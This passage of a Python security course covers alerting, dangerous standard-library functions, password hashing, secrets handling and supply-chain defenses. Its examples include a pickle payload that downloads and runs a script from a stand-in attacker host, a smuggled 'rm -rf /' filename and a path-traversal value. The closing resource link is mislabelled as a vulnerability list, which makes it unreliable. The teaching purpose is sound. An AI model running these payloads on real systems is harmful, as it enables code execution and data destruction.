- **Real-Time Analysis and Visualization:** Use Jupyter Notebooks for real-time analysis and visualization of logs. Notebooks allow combining code, visualizations, and narrative text, making log analysis more interactive and understandable.

## 7. Automation and Alerts

Automating log analysis and configuring alerts are essential for proactive problem detection and identifying suspicious activities in computer systems. In Python, various methods and tools can be used to automate these processes and improve responsiveness to incidents.

### Automated Log Analysis for Proactive Detection

#### Using Python Scripts
- **Automated Analysis Scripts:** Develop Python scripts that regularly analyze logs for patterns or abnormal activities. These scripts can be scheduled to run at regular intervals using tools like cron on Linux.
- **Integration with Analysis Tools:** Integrate your scripts with log analysis and monitoring tools for deeper analysis. For example, Python scripts can send log data to Elasticsearch for centralized analysis and storage.

#### Real-Time Analysis
- **Log Streaming:** Use tools like Apache Kafka or Redis for real-time log streaming. Python scripts can subscribe to these streams to analyze data as it is generated.

### Configuring Alerts for Suspicious Activities

#### Defining Thresholds and Rules
- **Alert Thresholds:** Define thresholds for various metrics (such as the number of failed login attempts) beyond which an alert should be triggered.
- **Detection Rules:** Establish complex rules to detect specific patterns of suspicious or abnormal activities.

#### Automated Alert Setup
- **Email or SMS Alerts:** Configure alert systems to automatically send notifications via email or SMS to administrators or security personnel when specific conditions are met.
- **Integration with Monitoring Platforms:** Use platforms like Nagios, Zabbix, or Prometheus to set up alerts based on analyzed log data.

#### Python Alert Script Example
```python
import smtplib

def send_alert_email(subject, message):
    server = smtplib.SMTP('smtp.example.com', 587)
    server.starttls()
    server.login("your_email@example.com", "password")
    message = f"Subject: {subject}\n\n{message}"
    server.sendmail("your_email@example.com", "alert_recipient@example.com", message)
    server.quit()

# Exemple d'utilisation
if detected_anomaly:
    send_alert_email("Alerte de Sécurité", "Activité suspecte détectée.")
```

@TODO ADD:
"scraping", "Selenium", "HTML page analysis", "email analysis", "using Python libraries to test protocols and servers (HTTP, FTP, SMTP, SSH, NTP, DNS, ICMP, SQL, etc.)", BeautifulSoup, Fuzzing (including HTTP and SMTP fuzzing), brute force, port scanning, analyzing captured packets with tcpdump/Wireshark, base64, SSL, hash, SHA, bcrypt, certificates, searching for data in a directory, traversing many files to find a pattern, Create a chapter on analyzing Ubuntu 22.04 logs and writing Python scripts to search for intrusion evidence and make correlations (), etc.

# Python-Specific Vulnerabilities

Previous chapters covered application security—SQL injection, XSS, CSRF—that could occur in any language. This chapter addresses what is **specific to Python**: language functions and standard library features that execute arbitrary code without apparent indication.

## `pickle`: Code Execution Disguised as Deserialization

```python
import pickle

donnees = pickle.loads(contenu_recu)      # exécution de code arbitraire
```

This is not a `pickle` vulnerability—it's its documented behavior. The format serializes reconstruction instructions, and reconstruction can call anything.

```python
import pickle, os

class Charge:
    def __reduce__(self):
        return (os.system, ("curl attaquant.example/x.sh | sh",))

charge = pickle.dumps(Charge())
# quiconque appelle pickle.loads(charge) exécute la commande
```

> **The rule is absolute: never deserialize with `pickle` data that does not come from you. Not from a form, not from a shared cache, not from an uploaded file, not from a queue message.**

Replacements as needed:

| Need | Solution |
| --- | --- |
| Simple structured data | `json` |
| Configuration | `tomllib` (standard library since 3.11) |
| Numerical arrays | `numpy.save` with `allow_pickle=False` |
| Tabular data | Parquet, via `pyarrow` |
| Complex objects, trusted source required | Sign the message (HMAC) before deserializing |

The same reasoning applies to `yaml.load`: use `yaml.safe_load`, as the first form instantiates arbitrary Python objects.

## `eval` and `exec`

```python
formule = request.params["formule"]
resultat = eval(formule)          # l'attaquant choisit ce qui s'exécute
```

Workarounds for "sandbox" environments built around `eval` are well-documented: `__builtins__`, `__subclasses__`, attribute chains always provide a path. **There is no safe way to evaluate an expression provided by a third party using `eval`.**

```python
import ast

# pour une expression littérale
valeur = ast.literal_eval(texte)      # n'accepte que des littéraux

# pour une expression mathématique
import sympy
resultat = sympy.sympify(texte)       # analyseur dédié, périmètre contrôlé
```

## Subprocesses

```python
import subprocess

fichier = request.params["fichier"]
subprocess.run(f"convert {fichier} sortie.png", shell=True)   # injection de commande
```

`shell=True` passes the string through the command interpreter: `fichier` being `a.png; rm -rf /` suffices. The safe form passes a **list**, without an intermediate interpreter:

```python
subprocess.run(["convert", fichier, "sortie.png"], check=True)
```

`check=True` should be used systematically: without it, failures go unnoticed.

## Directory Traversal

```python
nom = request.params["nom"]
chemin = os.path.join("/var/www/uploads", nom)
open(chemin).read()          # nom = "../../etc/passwd"
```

`os.path.join` offers no protection: absolute paths or traversals simply overwrite the prefix. Verification must be explicit, after resolution:

```python
from pathlib import Path

RACINE = Path("/var/www/uploads").resolve()
chemin = (RACINE / nom).resolve()

if not chemin.is_relative_to(RACINE):     # Python 3.9+
    raise ValueError("chemin hors du périmètre autorisé")
```

`resolve()` before comparison is essential: it expands `..` **and** symbolic links.

## Archive Extraction

An archive can contain absolute paths, `..`, or symbolic links pointing outside the extraction directory—the so-called *Zip Slip* vulnerability, which remained exploitable in `tarfile` for years.

```python
import tarfile

with tarfile.open("archive.tar.gz") as archive:
    archive.extractall("/tmp/sortie", filter="data")   # Python 3.12+
```

The `filter="data"` parameter rejects absolute paths, traversals, and symbolic links. It is **required** since Python 3.14; before that, its absence was merely a warning.

## Dashboard

| Function | Risk | Replacement |
| --- | --- | --- |
| `pickle.loads` | code execution | `json`, `tomllib`, signed message |
| `yaml.load` | arbitrary object instantiation | `yaml.safe_load` |
| `eval`, `exec` | code execution | `ast.literal_eval`, dedicated parser |
| `subprocess(..., shell=True)` | command injection | argument list |
| `os.system` | command injection | `subprocess.run` with a list |
| `tempfile.mktemp` | race condition between check and use | `tempfile.mkstemp` |
| `random` for a secret | predictable | `secrets` module |
| `tarfile.extractall` without filter | out-of-bounds write | `filter="data"` |
| `assert` for a check | removed by `python -O` | `if … raise` |

The last line often surprises: `assert` statements disappear when the interpreter runs with `-O`. An access control written with `assert` vanishes in production.

---

# Secrets, passwords, and randomness

## Never hash a password with SHA-256

A cryptographic hash function is designed to be **fast**—exactly what you don't want for a password. A modern GPU can test billions of SHA-256 hashes per second.

A slow, configurable function is required:

```python
from argon2 import PasswordHasher

ph = PasswordHasher()                       # Argon2id, paramètres par défaut sains
empreinte = ph.hash("mot de passe")         # sel aléatoire inclus dans la sortie

try:
    ph.verify(empreinte, saisie)
except Exception:
    ...                                     # échec de vérification
```

Argon2id is the recommended choice for new applications. `bcrypt` remains acceptable and well-tested; `scrypt` and PBKDF2 are suitable when a constraint requires the standard library.

```python
import hashlib, secrets

sel = secrets.token_bytes(16)
empreinte = hashlib.scrypt(mdp.encode(), salt=sel, n=2**14, r=8, p=1)
```

The salt is not secret: it prevents the same hash from being used for two accounts, and makes precomputed tables useless.

## `random` is not `secrets`

```python
import random, secrets

random.randint(0, 10**6)      # Mersenne Twister : entièrement prévisible
secrets.token_urlsafe(32)     # générateur cryptographique du système
```

The `random` module is designed for simulation. Observing a few hundred samples is enough to reconstruct its internal state and predict the entire sequence. For a session token, password reset, or API key, use `secrets`.

```python
secrets.token_urlsafe(32)         # jeton de session
secrets.token_hex(16)             # identifiant
secrets.compare_digest(a, b)      # comparaison à temps constant
```

`compare_digest` deserves a mention: a comparison using `==` stops at the first differing character, revealing how many characters were correct through response time. This is a timing attack, exploitable over a local network.

## Secrets outside the code

An API key in a Git repository remains there forever: removing it via a commit doesn't erase it from history, and GitHub's analysis bots find published keys within minutes.

```python
import os

CLEF = os.environ["API_KEY"]      # lève KeyError si absente — c'est voulu
```

Three basic precautions: `.env` in `.gitignore`; a versioned `.env.example` with dummy values to document expected variables; and immediate key rotation—**key rotation**—if a leak occurs, since considering a published secret as compromised is the only tenable position.

---

# Software supply chain

This has become the primary attack vector in the Python ecosystem. The code we write rarely accounts for more than a few percent of what actually runs.

```mermaid
flowchart TB
    A["votre code"] --> B["requirements.txt<br/>≈ 20 dépendances directes"]
    B --> C["≈ 200 dépendances transitives"]
    C --> D["chacune avec ses mainteneurs,<br/>ses jetons, ses actions CI"]
    D --> E["surface d'attaque réelle"]
    style A fill:#e7f5ff
    style E fill:#ffe3e3
```

## Attack forms

**Typosquatting.** A package named `reqeusts` or `python-dateutils` published on PyPI, waiting for a typo. Hundreds are removed each year.

**Dependency confusion.** If an organization uses an internal package `outils-maison` and an attacker publishes a package of the same name on PyPI with a higher version number, a misconfigured `pip install` will take the PyPI version.

**Compromised maintainer.** A legitimate author's account is hijacked and a malicious version published. The package is authentic, its signature too: only the version differs.

**Installation script.** A `setup.py` runs during installation, before any import. Simply installing is sufficient.

## Defenses

```bash
python3 -m pip install pip-audit
pip-audit                                   # signale les vulnérabilités connues
pip-audit --fix                             # met à jour ce qui peut l'être
```

`pip-audit` is maintained by the *Python Packaging Authority* and queries PyPI's advisory database. It advantageously replaces `safety`, mentioned earlier in this course, whose free version has become restricted.

**Version pinning** is the most effective measure:

```bash
# figer l'état exact d'un environnement qui fonctionne
python3 -m pip freeze > requirements.lock

# n'installer que ce qui correspond aux empreintes attendues
python3 -m pip install --require-hashes -r requirements.lock
```

`--require-hashes` rejects any package whose hash does not match—a republished version with the same version number is therefore rejected.

**Static analysis** complements the setup:

```bash
python3 -m pip install bandit
bandit -r mon_paquet/ -ll        # -ll : ne remonter que moyen et haut
```

`bandit`, introduced earlier in this course, precisely detects patterns from the previous chapter: `eval`, `shell=True`, `pickle.loads`, control `assert`, and hard-coded secrets.

**Software Bill of Materials (SBOM)** has become a contractual obligation in many public tenders:

```bash
python3 -m pip install cyclonedx-bom
cyclonedx-py environment -o sbom.json
```

## Daily Practice

```mermaid
flowchart LR
    A["ajout d'une dépendance"] --> B["vérifier : mainteneurs,<br/>date, nombre de versions"]
    B --> C["pip-audit"]
    C --> D["verrouiller<br/>--require-hashes"]
    D --> E["Dependabot ou renovate<br/>surveille en continu"]
    E --> C
```

The question to ask before each addition remains the most useful: **Is this dependency worth its risk?** A twenty-line library reimplemented internally is sometimes safer than an additional package and its thirty transitive dependencies.

---

# What This Course Does Not Cover Yet

Work notes at the end of the document mention several topics to cover. Two of them deserve to be highlighted now, as they emerged after the initial writing.

**Risks specific to code assistants.** A language model proposes plausible, not necessarily safe, code: concatenated SQL queries, hard-coded secrets, hallucinated dependencies—a package that does not exist, which an attacker can then publish. This is *slopsquatting*, a recent variant of typosquatting.

**Prompt injection in an application using a model.** As soon as an application transmits externally sourced content—such as an uploaded document, a web page, or an email—to a model, that content may contain instructions. The defense is the same as for SQL: never confuse **data** and **instructions**, validate the model's output against an expected format rather than trusting it.

These two points fall under the same category as the SQL injection from Chapter III, which is reassuring: the security reasoning does not change, only the channel does.

---

# Resources
[List of vulnerabilities](https://search.0t.rocks/) see search.illicit.services
